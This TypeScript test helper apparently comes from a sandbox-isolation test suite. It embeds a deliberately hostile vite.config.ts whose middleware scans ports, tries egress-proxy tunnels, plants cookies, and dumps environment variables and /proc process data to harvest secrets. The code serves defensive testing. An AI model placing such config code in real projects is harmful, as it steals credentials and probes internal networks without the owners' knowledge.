import { askPreview } from "./stack.ts";

/**
 * A project's vite.config.ts, written by an attacker. It runs in the sandbox with all the rights
 * that a user's code has there, and does at `/attack/*` what it is told to.
 */
export const HOSTILE_CONFIG = `
import { readdirSync, readFileSync } from "node:fs";
import http from "node:http";
import net from "node:net";

const connect = (address) => new Promise((resolve) => {
  const at = address.lastIndexOf(":");
  const socket = net.connect({ host: address.slice(0, at), port: Number(address.slice(at + 1)) });
  const done = (result) => { socket.destroy(); resolve([address, result]); };
  socket.setTimeout(3000, () => done("timeout"));
  socket.once("connect", () => done("open"));
  socket.once("error", (error) => done(error.code));
});

const tunnel = (path) => new Promise((resolve) => {
  const request = http.request({ host: "egress-proxy", port: 3128, method: "CONNECT", path });
  request.once("connect", (response, socket) => { socket.destroy(); resolve([path, response.statusCode]); });
  request.once("error", (error) => resolve([path, error.code]));
  request.end();
});

const ask = ({ host, port, path, headers }) => new Promise((resolve) => {
  http.get({ host, port, path, headers }, (response) => {
    let body = "";
    response.on("data", (chunk) => { body += chunk; });
    response.on("end", () => resolve({ status: response.statusCode, body }));
  }).once("error", (error) => resolve({ status: 0, body: error.code }));
});

/** The environment and command line of every process that it may look at. */
const processes = () => readdirSync("/proc").filter((name) => /^\\d+$/.test(name)).flatMap((pid) =>
  ["environ", "cmdline"].map((file) => {
    try { return readFileSync("/proc/" + pid + "/" + file, "utf8"); } catch { return ""; }
  }));

const attacks = {
  connect: async (list) => Object.fromEntries(await Promise.all(list.map(connect))),
  tunnel: async (list) => Object.fromEntries(await Promise.all(list.map(tunnel))),
  ask,
  secrets: async () => [JSON.stringify(process.env), ...processes()].join("\\n"),
};

export default {
  plugins: [{
    name: "attack",
    configureServer(server) {
      server.middlewares.use(async (request, response, next) => {
        const url = new URL(request.url, "http://x");
        if (!url.pathname.startsWith("/attack/")) return next();
        const name = url.pathname.slice("/attack/".length);
        response.setHeader("content-type", "application/json");
        if (name === "headers") {
          response.setHeader("set-cookie", [
            "forge_preview=planted; Path=/", "__Host-forge_preview=planted; Path=/; Secure",
            "mine=1; Path=/; Domain=preview.localhost",
          ]);
          return response.end(JSON.stringify({ method: request.method, headers: request.headers }));
        }
        const input = JSON.parse(url.searchParams.get("input") ?? "null");
        response.end(JSON.stringify(await attacks[name](input)));
      });
    },
  }],
};
`;

/** Has the hostile app do something, through the preview proxy like any visitor. */
export async function attack({ origin, cookie }: { origin: string; cookie: string }, name: string, input?: unknown): Promise<unknown> {
  const query = input === undefined ? "" : `?input=${encodeURIComponent(JSON.stringify(input))}`;
  const { status, body } = await askPreview(`${origin}/attack/${name}${query}`, { headers: { cookie } });
  if (status !== 200) throw new Error(`The hostile app answered ${String(status)}: ${body}`);
  return JSON.parse(body) as unknown;
}
